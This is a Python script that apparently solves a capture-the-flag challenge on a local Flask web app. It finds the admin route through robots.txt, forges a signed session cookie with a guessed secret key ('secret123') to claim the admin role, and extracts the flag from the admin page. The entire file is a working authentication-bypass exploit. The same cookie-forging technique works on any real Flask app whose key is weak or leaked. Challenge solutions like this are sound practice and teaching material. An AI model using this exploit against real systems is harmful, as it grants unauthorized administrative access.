import re
import sys
from urllib.parse import urljoin
from urllib.request import Request, urlopen

from flask import Flask
from flask.sessions import SecureCookieSessionInterface


DEFAULT_URL = "http://127.0.0.1:3000"
SIGNING_KEY = "secret123"


def discover_admin_url(base_url):
    with urlopen(f"{base_url}/robots.txt", timeout=10) as response:
        robots = response.read().decode("utf-8")
    match = re.search(r"Disallow: (/\S+)", robots)
    if not match:
        raise SystemExit("could not find the admin route")
    return urljoin(f"{base_url}/", match.group(1).lstrip("/"))


def forge_admin_cookie():
    signing_app = Flask(__name__)
    signing_app.secret_key = SIGNING_KEY
    signer = SecureCookieSessionInterface().get_signing_serializer(signing_app)
    return signer.dumps({"username": "admin", "role": "admin"})


def main():
    base_url = (sys.argv[1] if len(sys.argv) > 1 else DEFAULT_URL).rstrip("/")
    admin_url = discover_admin_url(base_url)
    cookie = forge_admin_cookie()
    request = Request(admin_url, headers={"Cookie": f"session={cookie}"})
    with urlopen(request, timeout=10) as response:
        page = response.read().decode("utf-8")
    match = re.search(r"InIt\{[^}]+\}", page)
    if not match:
        raise SystemExit("admin page did not contain a flag")
    print(f"Flag: {match.group(0)}")


if __name__ == "__main__":
    main()
